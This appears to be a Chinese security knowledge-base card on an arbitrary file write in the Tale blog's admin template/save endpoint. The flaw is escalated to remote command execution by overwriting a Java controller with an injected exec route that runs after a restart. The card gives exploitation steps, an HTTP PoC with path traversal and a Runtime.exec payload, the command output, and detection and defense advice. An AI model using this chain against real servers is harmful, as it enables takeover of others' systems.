---
id: web-java-rce-tale-template-save-source-route-injection
title: Tale 博客后台 template/save 任意文件写入：改控制器源码注入 @GetRoute exec 路由，重启后未授权命令执行
type: scenario
domain: web
path: web/java/rce
technique: java-template-save-arbitrary-write-route-injection-restart-rce
aliases:
- Tale 博客 任意文件写入
- admin/api/template/save
- TemplateParam fileName content
- 写 Java 源码加路由
- 重启 getshell
tags:
- java
- tale
- blade
- arbitrary-file-write
- route-injection
- rce
- code-audit
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V726
  verified_at: '2026-11-14T05:06:17+08:00'
  notes: 已对照原文与全部17张图核对：图7 saveTpl 源码（@PostRoute("template/save")、StringKit.isBlank(fileName)、themePath+fileName、Files.createFile/write）与卡内原理一致；图8/9 POST /admin/api/template/save fileName=../../...Desktop/1.txt 写入 1212112121 成功并在桌面确认；图10 覆盖 src/main/java/com/tale/controller/IndexController.java；图11 注入 @GetRoute("exec/:comm") + Runtime.getRuntime().exec(comm) + response.body(out)；图12 重启后未授权 GET /exec/id 返回 uid=501(again) gid=20(staff)，与卡内 PoC 回显逐字一致；图4 WebHook uri.startsWith(/admin) 鉴权逻辑与卡内说明一致。与 Halo savetpl 卡边界：Halo 卡止于任意文件写（dedup 报告 verdict=new），本卡为源码路由注入→重启 RCE，不同链，保留正确。原文未显式标注受影响版本，不设 affected_versions。未验证点：靶场未复跑
---

## 一句话结论

Tale 博客（Blade 框架）后台 `POST /admin/api/template/save` 把 `TemplateParam.fileName` 直接拼到主题模板目录后写入、不校验 `../`，登录后可把任意路径文件写成任意内容；把内容写成一段新增 `@GetRoute("exec/:comm")` 的控制器源码覆盖到源码树，等应用重启后即可通过该未授权路由用 `Runtime.getRuntime().exec` 执行系统命令。

## 原理

- `saveTpl(@BodyParam TemplateParam templateParam)` 仅用 `StringKit.isBlank(fileName)` 判空，随后 `themePath + File.separatorChar + fileName` 拼接并 `Files.createFile/write`；`fileName` 含 `../` 时可穿越到任意可写路径，`content` 完全可控。
- Tale 是 Blade 框架应用，控制器通过 `@Path`/`@GetRoute` 等注解注册路由。把恶意内容写入 `src/main/java/com/tale/controller/*.java`（或覆盖已有控制器），等于在编译期新增一个路由处理类；应用重启（重新编译/加载）后路由生效。
- 新增路由不经过后台鉴权：WebHook 只对 `uri.startsWith("/admin")` 的请求做登录校验，`/exec/...` 不在其范围，因此未授权即可访问。
- 控制器内直接 `Runtime.getRuntime().exec(comm)` 并把进程输出写回响应，形成命令回显；这是“任意文件写”升级为 RCE 的关键——文件写本身只要求后台账号（弱口令/默认口令即可获得）。
- 为什么必须重启：Java 源码需要重新编译加载才生效，本文场景在重启后验证命令执行成功（`GET /exec/id` 返回 `uid=...`）。

## 触发条件

- 攻击者拥有 Tale 后台登录权限（弱口令、默认口令或其它后台入口）。
- 应用对模板/源码目录可写，且 `fileName` 未过滤 `../`（该版本实现缺陷）。
- 知道或能推测源码树相对路径（错误页、公开仓库、默认结构均可提供），并且部署方式允许写源码后在重启时重新编译（如开发/默认启动方式）。
- 能触发应用重启（管理员操作、进程崩溃、定时重启等），或目标运行在源码热加载模式。

## 利用步骤

1. 登录后台，抓取 `POST /admin/api/template/save` 请求，记录 `X-CSRF-TOKEN` 与 Cookie。
2. 确认任意写：把 `fileName` 设为 `../../../../../../tmp/tale_test.txt`、`content` 设为标记字符串，提交后到目标路径确认文件生成。
3. 构造恶意控制器源码：在正常 `IndexController` 源码基础上加入 `@GetRoute("exec/:comm")` 方法，方法体 `Runtime.getRuntime().exec(comm)` 并把输出回显。
4. 用 `fileName=../../../../../../src/main/java/com/tale/controller/IndexController.java`（按实际源码树调整）覆盖控制器，`content` 为完整源码。
5. 触发应用重启；访问 `GET /exec/id` 或 `GET /exec/whoami`，确认未授权命令执行与回显。

## PoC

```http
POST /admin/api/template/save HTTP/1.1
Host: target
Cookie: SESSION=<admin session>
X-CSRF-TOKEN: <token>
Content-Type: application/json

{"fileName":"../../../../../../src/main/java/com/tale/controller/IndexController.java","content":"package com.tale.controller; ... @GetRoute(\"exec/:comm\") public RestResponse exec(@PathParam String comm, Response response) throws IOException { Process p = Runtime.getRuntime().exec(comm); ... }"}
```

```text
重启后:
GET /exec/id HTTP/1.1
Host: target

HTTP/1.1 200 OK
uid=501(again) gid=20(staff) ...
```

## 变体与关联

- 变体：不覆盖已有控制器，新建 `EvilController.java` 并确保包扫描路径覆盖；或改写模板文件结合模板引擎语法执行代码。
- 变体：仅任意文件写、不重启时，可覆盖 JSP/静态资源或配置文件，配合其他解析点利用。
- 关联：[[web-java-framework-blade-route-memshell]]（Blade 运行时动态注册路由内存马，无需重启）；[[web-generic-ssti-mcms-template-edit-freemarker-rce]]（后台模板编辑写文件后由模板引擎触发）。
- 边界：生产环境以只读镜像/不可写源码目录运行时不成立；无重启权限时只能等待自然重启；覆盖源码可能破坏应用导致重启失败。

## 检测与防御

- 检测：后台 `template/save` 请求的 `fileName` 含 `../`；源码目录出现异常新文件/控制器被改写；重启后出现未注册的 `/exec/...` 等路由；进程树出现 Web 进程 `Runtime.exec` 子进程。
- 防御：`fileName` 使用 basename 并做白名单后缀/目录校验（`Path.normalize` + 固定根目录前缀判断）；模板目录与源码目录分离且只读；后台强制强口令与二次鉴权；重启/部署走可信流水线并校验源码完整性。
